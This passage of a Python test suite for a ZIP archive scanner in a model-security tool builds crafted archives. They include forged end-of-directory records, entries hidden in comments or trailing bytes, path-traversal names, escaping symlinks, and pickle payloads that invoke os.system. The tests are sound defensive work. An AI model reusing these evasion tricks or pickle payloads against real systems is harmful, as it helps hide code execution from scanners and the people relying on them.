        duplicate_directory_offset = len(archive_bytes)
        forged_eocd = struct.pack(
            "<4s4H2LH",
            b"PK\x05\x06",
            0,
            0,
            10001,
            10001,
            len(central_directory),
            duplicate_directory_offset,
            0,
        )
        archive_bytes.extend(central_directory + forged_eocd)
        archive_path.write_bytes(archive_bytes)

        result = ZipScanner().scan(str(archive_path))

        assert result.success is True
        assert result.metadata["zip_entry_count_preflight"] == 1
        assert any(
            check.name == "Entry Count Limit Check"
            and check.status == CheckStatus.PASSED
            and check.details["entries"] == 1
            for check in result.checks
        )

    def test_valid_empty_eocd_in_comment_fails_closed_when_parser_hides_entries(self, tmp_path: Path) -> None:
        """A valid EOCD in a comment must not hide entries from the stdlib parser."""
        archive_path = tmp_path / "ambiguous_empty_eocd.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("payload.pkl", b'cos\nsystem\n(S"echo hidden"\ntR.')

        archive_bytes = bytearray(archive_path.read_bytes())
        real_eocd_index = archive_bytes.rfind(b"PK\x05\x06")
        assert real_eocd_index >= 0
        fake_empty_eocd = b"PK\x05\x06" + (b"\x00" * 18)
        archive_bytes[real_eocd_index + 20 : real_eocd_index + 22] = len(fake_empty_eocd).to_bytes(2, "little")
        archive_bytes.extend(fake_empty_eocd)
        archive_path.write_bytes(archive_bytes)

        result = ZipScanner().scan(str(archive_path))

        assert result.success is False
        assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
        assert _has_failed_preflight_message(result, "changed between preflight and parsing (1 != 0)")

    def test_appended_empty_eocd_fails_closed_before_content_is_hidden(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "appended_empty_eocd.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("payload.pkl", b'cos\nsystem\n(S"echo hidden"\ntR.')

        fake_empty_eocd = bytearray(b"PK\x05\x06" + (b"\x00" * 18))
        fake_empty_eocd[16:20] = (1).to_bytes(4, "little")
        archive_path.write_bytes(archive_path.read_bytes() + fake_empty_eocd)

        _forbid_zipfile_open(monkeypatch, "appended EOCD records must fail before ZipFile construction")

        result = ZipScanner().scan(str(archive_path))

        assert result.success is False
        assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
        assert _has_failed_preflight_message(result, "ambiguous")

    def test_local_entry_appended_after_eocd_fails_closed_before_zipfile_open(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "appended_local_entry.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("safe.txt", "safe")

        filename = b"payload.pkl"
        payload = b'cos\nsystem\n(S"echo hidden"\ntR.'
        local_header = bytearray(30)
        local_header[0:4] = b"PK\x03\x04"
        local_header[4:6] = (20).to_bytes(2, "little")
        local_header[14:18] = zlib.crc32(payload).to_bytes(4, "little")
        local_header[18:22] = len(payload).to_bytes(4, "little")
        local_header[22:26] = len(payload).to_bytes(4, "little")
        local_header[26:28] = len(filename).to_bytes(2, "little")
        archive_path.write_bytes(archive_path.read_bytes() + local_header + filename + payload)

        with zipfile.ZipFile(archive_path) as archive:
            assert archive.namelist() == ["safe.txt"]

        _forbid_zipfile_open(monkeypatch, "trailing local entries must fail before ZipFile construction")

        result = ZipScanner().scan(str(archive_path))

        assert result.success is False
        assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
        assert _has_failed_preflight_message(result, "trailing data contains an unreferenced local entry")

    def test_local_entry_hidden_in_eocd_comment_fails_closed_before_zipfile_open(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "comment_hidden_local_entry.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("safe.txt", "safe")

        filename = b"payload.pkl"
        payload = b'cos\nsystem\n(S"echo hidden"\ntR.'
        local_header = bytearray(30)
        local_header[0:4] = b"PK\x03\x04"
        local_header[4:6] = (20).to_bytes(2, "little")
        local_header[14:18] = zlib.crc32(payload).to_bytes(4, "little")
        local_header[18:22] = len(payload).to_bytes(4, "little")
        local_header[22:26] = len(payload).to_bytes(4, "little")
        local_header[26:28] = len(filename).to_bytes(2, "little")
        hidden_record = bytes(local_header) + filename + payload

        archive_bytes = bytearray(archive_path.read_bytes())
        eocd_index = archive_bytes.rfind(b"PK\x05\x06")
        assert eocd_index >= 0
        archive_bytes[eocd_index + 20 : eocd_index + 22] = len(hidden_record).to_bytes(2, "little")
        archive_path.write_bytes(archive_bytes + hidden_record)

        with zipfile.ZipFile(archive_path) as archive:
            assert archive.namelist() == ["safe.txt"]

        _forbid_zipfile_open(monkeypatch, "comment-hidden local entries must fail before ZipFile construction")

        result = ZipScanner().scan(str(archive_path))

        assert result.success is False
        assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
        assert _has_failed_preflight_message(result, "trailing data contains an unreferenced local entry")

    def test_trailing_local_header_near_match_remains_clean(self, tmp_path: Path) -> None:
        _assert_zip_trailer_near_match(
            tmp_path, ("trailing_local_header_near_match.zip"), (b"PK\x03\x05 benign trailer")
        )

    def test_trailing_local_header_signature_without_record_remains_clean(self, tmp_path: Path) -> None:
        _assert_zip_trailer_near_match(
            tmp_path, ("trailing_local_header_signature.zip"), (b"benign trailer PK\x03\x04 not a local record")
        )

    def test_local_entry_candidate_payload_validation_has_total_work_budget(self) -> None:
        payload = bytearray(4 * 1024 * 1024)
        candidate_payload_size = 2 * 1024 * 1024
        for offset in range(0, 128 * 32, 32):
            header = bytearray(30)
            header[0:4] = b"PK\x03\x04"
            header[4:6] = (20).to_bytes(2, "little")
            header[18:22] = candidate_payload_size.to_bytes(4, "little")
            header[22:26] = candidate_payload_size.to_bytes(4, "little")
            header[26:28] = (1).to_bytes(2, "little")
            payload[offset : offset + 30] = header
            payload[offset + 30] = ord("x")

        handle = ReadTrackingBuffer(payload)
        with pytest.raises(zip_scanner_module._InvalidZipDirectory, match="bounded work budget"):
            ZipScanner._has_unreferenced_local_entry_ending_at(handle, len(payload))

        assert handle.bytes_read < 64 * 1024 * 1024

    def test_local_entry_data_descriptor_search_has_total_work_budget(self) -> None:
        streamed_header = bytearray(30)
        streamed_header[0:4] = b"PK\x03\x04"
        streamed_header[4:6] = (20).to_bytes(2, "little")
        streamed_header[6:8] = (0x0008).to_bytes(2, "little")
        streamed_header[26:28] = (1).to_bytes(2, "little")
        candidate = bytes(streamed_header) + b"x"
        payload = candidate * 250

        with pytest.raises(zip_scanner_module._InvalidZipDirectory, match=r"descriptor search.*bounded work budget"):
            ZipScanner._has_unreferenced_local_entry_ending_at(io.BytesIO(payload), len(payload))

    def test_appended_empty_eocd_cannot_hide_invalid_real_directory(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "appended_empty_hides_invalid.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("payload.pkl", b'cos\nsystem\n(S"echo hidden"\ntR.')

        archive_bytes = bytearray(archive_path.read_bytes())
        real_eocd_index = archive_bytes.rfind(b"PK\x05\x06")
        assert real_eocd_index >= 0
        archive_bytes[real_eocd_index + 8 : real_eocd_index + 10] = (2).to_bytes(2, "little")
        archive_bytes[real_eocd_index + 10 : real_eocd_index + 12] = (2).to_bytes(2, "little")
        archive_bytes.extend(b"PK\x05\x06" + (b"\x00" * 18))
        archive_path.write_bytes(archive_bytes)

        _assert_omitted_record_rejected(
            archive_path, monkeypatch, "invalid real directories must fail before ZipFile construction"
        )

    def test_eocd_shaped_stored_member_content_is_not_treated_as_ambiguous(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "benign_member_signature.zip"
        with zipfile.ZipFile(archive_path, "w", compression=zipfile.ZIP_STORED) as archive:
            archive.writestr("signature.bin", b"PK\x05\x06" + (b"\x00" * 18))

        result = ZipScanner().scan(str(archive_path))

        assert result.success is True
        assert not any(check.name == "ZIP Central Directory Preflight" for check in result.checks)
        assert any(
            check.name == "Entry Count Limit Check"
            and check.status == CheckStatus.PASSED
            and check.details["entries"] == 1
            for check in result.checks
        )

    def test_stored_nested_zip_eocd_is_not_treated_as_top_level_ambiguity(self, tmp_path: Path) -> None:
        inner_archive = io.BytesIO()
        with zipfile.ZipFile(inner_archive, "w") as archive:
            archive.writestr("note.txt", "safe")

        archive_path = tmp_path / "stored_nested.zip"
        with zipfile.ZipFile(archive_path, "w", compression=zipfile.ZIP_STORED) as archive:
            archive.writestr("nested.bin", inner_archive.getvalue())

        result = ZipScanner().scan(str(archive_path))

        assert result.success is True
        assert not _failed_checks(result, "ZIP Central Directory Preflight")

    def test_symlink_local_metadata_mismatch_reports_critical_finding(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "mismatched-symlink-name.zip"
        link_name = "link.txt"
        with zipfile.ZipFile(archive_path, "w") as archive:
            info = zipfile.ZipInfo(link_name)
            info.create_system = 3
            info.external_attr = (stat.S_IFLNK | 0o777) << 16
            archive.writestr(info, "safe-target")

        with zipfile.ZipFile(archive_path) as archive:
            header_offset = archive.getinfo(link_name).header_offset
        archive_bytes = bytearray(archive_path.read_bytes())
        filename_length = struct.unpack_from("<H", archive_bytes, header_offset + 26)[0]
        filename_start = header_offset + 30
        archive_bytes[filename_start : filename_start + filename_length] = b"x" * filename_length
        archive_path.write_bytes(archive_bytes)

        result = ZipScanner().scan(str(archive_path))

        assert result.success is False
        assert any(check.rule_code == "S902" for check in result.checks)
        symlink_check = next(
            check
            for check in result.checks
            if check.name == "Symlink Safety Validation" and check.details.get("entry") == link_name
        )
        assert symlink_check.status == CheckStatus.FAILED
        assert symlink_check.severity == IssueSeverity.CRITICAL
        assert symlink_check.rule_code == "S406"
        assert symlink_check.details["target_class"] == "invalid"

    def test_many_eocd_signatures_in_stored_member_are_not_treated_as_candidates(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "many_eocd_signatures.zip"
        payload = (b"PK\x05\x06" + (b"A" * 16) + b"\x00\x00") * 16
        with zipfile.ZipFile(archive_path, "w", compression=zipfile.ZIP_STORED) as archive:
            archive.writestr("payload.bin", payload)

        result = ZipScanner(config={ZIP_SECURITY_ONLY_MEMBER_ENTRIES_CONFIG_KEY: ["payload.bin"]}).scan(
            str(archive_path)
        )

        assert result.success is True
        assert not _failed_checks(result, "ZIP Central Directory Preflight")

    def test_scan_reuses_preflight_file_handle_for_zipfile(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "same_handle.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("safe.txt", "safe")

        original_zipfile = zipfile.ZipFile
        opened_with_handle = False

        def capture_zipfile(file: Any, *args: Any, **kwargs: Any) -> zipfile.ZipFile:
            nonlocal opened_with_handle
            opened_with_handle = not isinstance(file, (str, bytes, os.PathLike))
            return original_zipfile(file, *args, **kwargs)

        monkeypatch.setattr(zip_scanner_module.zipfile, "ZipFile", capture_zipfile)

        result = ZipScanner().scan(str(archive_path))

        assert result.success is True
        assert opened_with_handle is True

    def test_owned_archive_handle_closes_when_consumer_raises(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "owned_handle.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("safe.txt", "safe")

        opened_handle: Any = None
        try:
            with ZipScanner._open_archive_handle(str(archive_path), None) as handle:
                opened_handle = handle
                raise RuntimeError("stop scan")
        except RuntimeError as exc:
            assert str(exc) == "stop scan"

        assert opened_handle is not None
        assert opened_handle.closed is True

    def test_max_entries_limit_zip64_preflight_rejects_before_zipfile_open(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        """ZIP64 EOCD counts should also enforce the cap before central-directory parsing."""
        archive_path = tmp_path / "zip64_many_entries.zip"
        central_directory_parts: list[bytes] = []
        for name in (b"one", b"two", b"three"):
            header = bytearray(46)
            header[0:4] = b"PK\x01\x02"
            header[28:30] = len(name).to_bytes(2, "little")
            central_directory_parts.append(bytes(header) + name)
        central_directory = b"".join(central_directory_parts)
        zip64_eocd_offset = len(central_directory)
        zip64_eocd = bytearray(56)
        zip64_eocd[0:4] = b"PK\x06\x06"
        zip64_eocd[4:12] = (44).to_bytes(8, "little")
        zip64_eocd[24:32] = (3).to_bytes(8, "little")
        zip64_eocd[32:40] = (3).to_bytes(8, "little")
        zip64_eocd[40:48] = len(central_directory).to_bytes(8, "little")
        zip64_eocd[48:56] = (0).to_bytes(8, "little")
        locator = bytearray(20)
        locator[0:4] = b"PK\x06\x07"
        locator[8:16] = zip64_eocd_offset.to_bytes(8, "little")
        locator[16:20] = (1).to_bytes(4, "little")
        eocd = bytearray(22)
        eocd[0:4] = b"PK\x05\x06"
        eocd[8:10] = (0xFFFF).to_bytes(2, "little")
        eocd[10:12] = (0xFFFF).to_bytes(2, "little")
        eocd[12:16] = (0xFFFFFFFF).to_bytes(4, "little")
        eocd[16:20] = (0xFFFFFFFF).to_bytes(4, "little")
        archive_path.write_bytes(central_directory + zip64_eocd + locator + eocd)

        _forbid_zipfile_open(monkeypatch, "ZIP64 entry-count preflight should stop before ZipFile construction")

        result = ZipScanner(config={"max_zip_entries": 2}).scan(str(archive_path))

        assert result.success is False
        assert result.metadata["zip_entry_count_preflight"] == 3
        assert "zip_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
        assert any(
            check.details["entries"] == 3 and check.details["entry_count_source"] == "central_directory_preflight"
            for check in _failed_checks(result, "Entry Count Limit Check")
        )

    def test_valid_small_zip64_at_exact_limit_still_scans(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "small_zip64.zip"
        monkeypatch.setattr(zipfile, "ZIP64_LIMIT", 0)
        with zipfile.ZipFile(archive_path, "w", allowZip64=True) as archive:
            archive.writestr("one.txt", "one")
            archive.writestr("two.txt", "two")

        result = ZipScanner(config={"max_zip_entries": 2}).scan(str(archive_path))

        assert result.success is True
        assert result.metadata["zip_entry_count_preflight"] == 2
        assert any(
            check.name == "Entry Count Limit Check"
            and check.status == CheckStatus.PASSED
            and check.details["entry_count_source"] == "central_directory_preflight"
            for check in result.checks
        )

    def test_max_entries_limit_post_open_fallback_rejects_when_preflight_unavailable(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        """If EOCD preflight cannot determine a count, the post-open cap still fails closed."""
        archive_path = tmp_path / "fallback_many_entries.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("one.txt", "one")
            archive.writestr("two.txt", "two")

        scanner = ZipScanner(config={"max_zip_entries": 1})
        monkeypatch.setattr(
            scanner,
            "_preflight_zip_directory",
            lambda _handle, _max_entries, _max_directory_size: None,
        )

        result = scanner.scan(str(archive_path))

        assert result.success is False
        assert "zip_entry_count_preflight" not in result.metadata
        assert "zip_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
        assert any(
            check.details["entries"] == 2 and check.details["entry_count_source"] == "post_open_fallback"
            for check in _failed_checks(result, "Entry Count Limit Check")
        )

    def test_max_entries_exact_limit_still_scans_malicious_member(self, tmp_path: Path) -> None:
        """An archive at the entry cap should still inspect and report dangerous members."""
        archive_path = tmp_path / "exact_limit_malicious.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("payload.pkl", b'cos\nsystem\n(S"echo exact limit"\ntR.')
            archive.writestr("notes.txt", "benign")

        result = ZipScanner(config={"max_zip_entries": 2}).scan(str(archive_path))

        assert result.success is False
        assert any(
            check.name == "Entry Count Limit Check"
            and check.status == CheckStatus.PASSED
            and check.details["entries"] == 2
            and check.details["entry_count_source"] == "central_directory_preflight"
            for check in result.checks
        )
        assert any(
            issue.severity == IssueSeverity.CRITICAL
            and issue.details.get("zip_entry") == "payload.pkl"
            and ("os.system" in issue.message.lower() or "posix.system" in issue.message.lower())
            for issue in result.issues
        )

    def test_max_entries_exact_limit_benign_archive_succeeds(self, tmp_path: Path) -> None:
        """A benign archive exactly at the cap should not be treated as an entry-count bomb."""
        archive_path = tmp_path / "exact_limit_benign.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("one.txt", "one")
            archive.writestr("two.txt", "two")

        result = ZipScanner(config={"max_zip_entries": 2}).scan(str(archive_path))

        assert result.success is True
        assert not result.has_errors
        assert any(
            check.name == "Entry Count Limit Check"
            and check.status == CheckStatus.PASSED
            and check.details["entries"] == 2
            and check.details["max_entries"] == 2
            for check in result.checks
        )

    def test_aggregate_size_limit_uses_public_scan_limits(self) -> None:
        """Public size limits should constrain ZIP aggregate extraction by default."""
        assert ZipScanner(config={"max_total_size": 12})._get_max_total_uncompressed_size() == 12
        assert ZipScanner(config={"max_file_size": 12})._get_max_total_uncompressed_size() == 12
        assert (
            ZipScanner(
                config={
                    "max_zip_total_uncompressed_size": 20,
                    "max_total_size": 12,
                }
            )._get_max_total_uncompressed_size()
            == 12
        )
        assert ZipScanner(config={"max_zip_total_uncompressed_size": 0})._get_max_total_uncompressed_size() == (
            ZipScanner.UNLIMITED_ARCHIVE_SIZE
        )
        assert (
            ZipScanner(
                config={
                    "max_zip_total_uncompressed_size": 0,
                    "max_total_size": 12,
                }
            )._get_max_total_uncompressed_size()
            == 12
        )

    def test_get_max_entry_size_uses_entry_limit_when_file_size_is_unlimited(self) -> None:
        """An unlimited top-level file-size config should not hide explicit ZIP entry limits."""
        assert ZipScanner(config={"max_file_size": 0, "max_entry_size": 128})._get_max_entry_size() == 128

    def test_zip_preserves_deferred_entry_limit_for_nested_tar(self, tmp_path: Path) -> None:
        class LazyLimits(dict[str, Any]):
            def get(self, key: str, default: Any = None) -> Any:
                if key == "max_entry_size":
                    self[key] = 64
                return super().get(key, default)

        inner = io.BytesIO()
        with tarfile.open(fileobj=inner, mode="w") as tar:
            member = tarfile.TarInfo("inner.txt")
            member.size = 128
            tar.addfile(member, io.BytesIO(b"x" * member.size))
        path = tmp_path / "outer.zip"
        with zipfile.ZipFile(path, "w") as archive:
            archive.writestr("bundle.tar", inner.getvalue())

        result = ZipScanner(config=LazyLimits(max_file_size=32768)).scan(str(path))
        assert not result.success
        assert "tar_entry_extraction_incomplete" in result.metadata["scan_outcome_reasons"]

    def test_aggregate_uncompressed_size_limit_fails_before_extraction(self, tmp_path: Path) -> None:
        """Small entries split across a ZIP should still be bounded by an aggregate budget."""
        archive_path = tmp_path / "split_budget.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("one.bin", b"A" * 8)
            archive.writestr("two.bin", b"B" * 8)

        def nested_scan(_path: str, _config: dict[str, Any]) -> ScanResult:
            raise AssertionError("aggregate size preflight should stop before extracting members")

        result = ZipScanner(
            config={
                NESTED_SCAN_CALLBACK_CONFIG_KEY: nested_scan,
                "max_entry_size": 8,
                "max_zip_total_uncompressed_size": 12,
            },
        ).scan(str(archive_path))

        assert result.success is False
        assert result.metadata["archive_uncompressed_size"] == 16
        assert result.metadata["max_zip_total_uncompressed_size"] == 12
        assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
        assert "zip_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
        assert any(
            check.details["archive_uncompressed_size"] == 16 and check.details["max_zip_total_uncompressed_size"] == 12
            for check in _failed_checks(result, "ZIP Aggregate Size Limit Check")
        )

    def test_aggregate_uncompressed_size_limit_preserves_traversal_findings(self, tmp_path: Path) -> None:
        """Oversized ZIPs should still report deterministic path metadata findings."""
        archive_path = tmp_path / "oversized_traversal.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("../evil.txt", b"x")
            archive.writestr("filler.bin", b"A" * 16)

        def nested_scan(_path: str, _config: dict[str, Any]) -> ScanResult:
            raise AssertionError("aggregate size preflight should stop before extracting members")

        result = ZipScanner(
            config={
                NESTED_SCAN_CALLBACK_CONFIG_KEY: nested_scan,
                "max_zip_total_uncompressed_size": 10,
            },
        ).scan(str(archive_path))

        assert result.success is False
        assert result.has_errors is True
        assert result.metadata["archive_declared_uncompressed_size"] == 17
        assert result.metadata["archive_uncompressed_size"] == 16
        assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
        assert any(issue.rule_code == "S405" and issue.details.get("entry") == "../evil.txt" for issue in result.issues)
        assert any(issue.rule_code == "S410" for issue in result.issues)

    def test_aggregate_uncompressed_size_limit_preserves_symlink_findings(self, tmp_path: Path) -> None:
        """Oversized ZIPs should still report deterministic unsafe symlink metadata."""
        archive_path = tmp_path / "oversized_symlink.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            info = zipfile.ZipInfo("link.txt")
            info.create_system = 3
            info.external_attr = (stat.S_IFLNK | 0o777) << 16
            archive.writestr(info, "../outside.txt")
            archive.writestr("filler.bin", b"A" * 16)

        def nested_scan(_path: str, _config: dict[str, Any]) -> ScanResult:
            raise AssertionError("aggregate size preflight should stop before extracting members")

        result = ZipScanner(
            config={
                NESTED_SCAN_CALLBACK_CONFIG_KEY: nested_scan,
                "max_zip_total_uncompressed_size": 10,
            },
        ).scan(str(archive_path))

        assert result.success is False
        assert result.has_errors is True
        assert result.metadata["archive_declared_uncompressed_size"] == 30
        assert result.metadata["archive_uncompressed_size"] == 16
        assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
        assert any(issue.rule_code == "S406" and issue.details.get("entry") == "link.txt" for issue in result.issues)
        assert any(issue.rule_code == "S410" for issue in result.issues)

    def test_aggregate_uncompressed_size_limit_excludes_symlink_target_bytes(self, tmp_path: Path) -> None:
        """Symlink target strings should not count toward bytes the scanner extracts."""
        archive_path = tmp_path / "symlink_only.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            info = zipfile.ZipInfo("link.txt")
            info.create_system = 3
            info.external_attr = (stat.S_IFLNK | 0o777) << 16
            archive.writestr(info, "safe-target.txt")

        def nested_scan(_path: str, _config: dict[str, Any]) -> ScanResult:
            raise AssertionError("symlink entries should not be extracted")

        result = ZipScanner(
            config={
                NESTED_SCAN_CALLBACK_CONFIG_KEY: nested_scan,
                "max_zip_total_uncompressed_size": 1,
            },
        ).scan(str(archive_path))

        assert result.success is True
        assert result.metadata["archive_declared_uncompressed_size"] == len("safe-target.txt")
        assert result.metadata["archive_uncompressed_size"] == 0
        assert any(
            check.name == "ZIP Aggregate Size Limit Check"
            and check.status == CheckStatus.PASSED
            and check.details["archive_uncompressed_size"] == 0
            for check in result.checks
        )

    def test_aggregate_uncompressed_size_limit_allows_near_match(self, tmp_path: Path) -> None:
        """Archives at the aggregate budget should continue through normal member scanning."""
        archive_path = tmp_path / "within_budget.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("one.bin", b"A" * 6)
            archive.writestr("two.bin", b"B" * 6)

        scanned_entries = 0

        def nested_scan(path: str, _config: dict[str, Any]) -> ScanResult:
            nonlocal scanned_entries
            scanned_entries += 1
            nested_result = ScanResult(scanner_name="test_nested")
            nested_result.bytes_scanned = Path(path).stat().st_size
            nested_result.finish(success=True)
            return nested_result

        result = ZipScanner(
            config={
                NESTED_SCAN_CALLBACK_CONFIG_KEY: nested_scan,
                "max_entry_size": 8,
                "max_zip_total_uncompressed_size": 12,
            },
        ).scan(str(archive_path))

        assert result.success is True
        assert scanned_entries == 2
        assert result.metadata["archive_uncompressed_size"] == 12
        assert any(
            check.name == "ZIP Aggregate Size Limit Check"
            and check.status == CheckStatus.PASSED
            and check.details["archive_uncompressed_size"] == 12
            for check in result.checks
        )

    def test_core_zip_aggregate_limit_fails_closed_with_exit_code_and_cache(self, tmp_path: Path) -> None:
        """Aggregate ZIP truncation should expose success, exit-code, and cache semantics."""
        archive_path = tmp_path / "cached_split_budget.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("one.bin", b"A" * 8)
            archive.writestr("two.bin", b"B" * 8)

        config: dict[str, Any] = {
            "cache_enabled": True,
            "cache_dir": str(tmp_path / "scan-cache"),
            "max_zip_total_uncompressed_size": 12,
        }

        first_result = core.scan_model_directory_or_file(str(archive_path), **config)
        second_result = core.scan_model_directory_or_file(str(archive_path), **config)

        for audit_result in (first_result, second_result):
            metadata = audit_result.file_metadata[str(archive_path)]
            assert audit_result.success is False
            assert audit_result.has_errors is False
            assert core.determine_exit_code(audit_result) == 1
            assert metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
            assert metadata["analysis_incomplete"] is True
            assert "zip_analysis_incomplete" in metadata["scan_outcome_reasons"]
            assert metadata["archive_uncompressed_size"] == 16
            assert any("ZIP total uncompressed size exceeds limit" in issue.message for issue in audit_result.issues)

    def test_core_zip_partial_nested_scan_without_findings_returns_exit_code_2(self, tmp_path: Path) -> None:
        """A failed nested ZIP member scan with no finding should stay inconclusive in aggregate output."""
        archive_path = tmp_path / "nested_failure.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("member.bin", b"payload")

        scan_kwargs: dict[str, Any] = {NESTED_SCAN_CALLBACK_CONFIG_KEY: scan_nested_unsuccessful}
        audit_result = core.scan_model_directory_or_file(
            str(archive_path),
            cache_enabled=False,
            **scan_kwargs,
        )

        metadata = audit_result.file_metadata[str(archive_path)]
        assert metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
        assert metadata["analysis_incomplete"] is True
        assert audit_result.success is False
        assert core.determine_exit_code(audit_result) == 2

    def test_core_zip_nested_scan_exception_without_findings_returns_exit_code_2(self, tmp_path: Path) -> None:
        """An unavailable nested member scan is incomplete coverage, not a finding."""
        archive_path = tmp_path / "nested_scan_exception.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("member.bin", b"ordinary member")

        def nested_scan(_path: str, _config: dict[str, Any]) -> ScanResult:
            raise RuntimeError("nested scanner unavailable")

        scan_kwargs: dict[str, Any] = {NESTED_SCAN_CALLBACK_CONFIG_KEY: nested_scan}
        audit_result = core.scan_model_directory_or_file(
            str(archive_path),
            cache_enabled=False,
            **scan_kwargs,
        )

        metadata = audit_result.file_metadata[str(archive_path)]
        assert "zip_entry_scan_incomplete" in metadata["scan_outcome_reasons"]
        entry_issues = [issue for issue in audit_result.issues if issue.message.startswith("Error scanning ZIP entry")]
        assert len(entry_issues) == 1
        assert entry_issues[0].severity == IssueSeverity.INFO
        assert core.determine_exit_code(audit_result) == 2

    def test_nested_scan_exception_name_cannot_inherit_symlink_severity_override(self, tmp_path: Path) -> None:
        """Coverage gaps remain scan errors even when an entry name resembles a symlink signal."""
        archive_path = tmp_path / "nested_failure_named_symlink.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("symlink.txt", b"ordinary member")

        def nested_scan(_path: str, _config: dict[str, Any]) -> ScanResult:
            raise RuntimeError("nested scanner unavailable")

        scan_kwargs: dict[str, Any] = {NESTED_SCAN_CALLBACK_CONFIG_KEY: nested_scan}
        set_config(ModelAuditConfig(severity={"S406": Severity.CRITICAL}))
        try:
            result = ZipScanner(config=scan_kwargs).scan(str(archive_path))
            aggregate = core.scan_model_directory_or_file(
                str(archive_path),
                cache_enabled=False,
                **scan_kwargs,
            )
        finally:
            reset_config()

        entry_checks = [check for check in result.checks if check.name == "ZIP Entry Scan"]
        assert len(entry_checks) == 1
        assert entry_checks[0].rule_code == "S902"
        assert entry_checks[0].severity == IssueSeverity.INFO
        assert not any(check.rule_code == "S406" for check in result.checks)
        assert core.determine_exit_code(aggregate) == 2

    def test_zip_nested_critical_finding_does_not_mark_archive_incomplete(self, tmp_path: Path) -> None:
        """Real nested findings should fail the archive without claiming partial traversal."""
        archive_path = tmp_path / "nested_critical.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("model.pkl", b"payload")

        result = ZipScanner(config={NESTED_SCAN_CALLBACK_CONFIG_KEY: nested_scan}).scan(str(archive_path))

        assert result.success is False
        assert result.has_errors is True
        assert "scan_outcome" not in result.metadata
        assert result.metadata.get("analysis_incomplete") is not True
        assert any(check.name == "Nested Critical Finding" for check in result.checks)

    def test_zip_incomplete_metadata_survives_cache_roundtrip(self, tmp_path: Path) -> None:
        """Cache conversion should preserve explicit partial-archive outcome metadata."""
        archive_path = tmp_path / "cached_many_entries.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("one.txt", "one")
            archive.writestr("two.txt", "two")

        config = {
            "cache_enabled": True,
            "cache_dir": str(tmp_path / "scan-cache"),
            "max_zip_entries": 1,
        }

        first_result = core.scan_file(str(archive_path), config=config)
        second_result = core.scan_file(str(archive_path), config=config)

        assert first_result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
        assert "zip_analysis_incomplete" in first_result.metadata["scan_outcome_reasons"]
        assert second_result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
        assert "zip_analysis_incomplete" in second_result.metadata["scan_outcome_reasons"]

    def test_oversized_symlink_target_fails_closed(self, tmp_path: Path) -> None:
        """Symlink targets should be read with a bounded cap instead of being silently trusted."""
        import stat

        archive_path = tmp_path / "oversized_symlink.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            info = zipfile.ZipInfo("link.txt")
            info.create_system = 3
            info.external_attr = (stat.S_IFLNK | 0o777) << 16
            archive.writestr(info, "a" * (ZipScanner.MAX_SYMLINK_TARGET_BYTES + 1))

        set_config(ModelAuditConfig(severity={"S406": Severity.CRITICAL}))
        try:
            result = self.scanner.scan(str(archive_path))
        finally:
            reset_config()

        assert result.success is False
        symlink_checks = _failed_checks(result, "Symlink Safety Validation")
        assert len(symlink_checks) == 1
        assert "symlink target exceeds maximum size" in symlink_checks[0].message.lower()
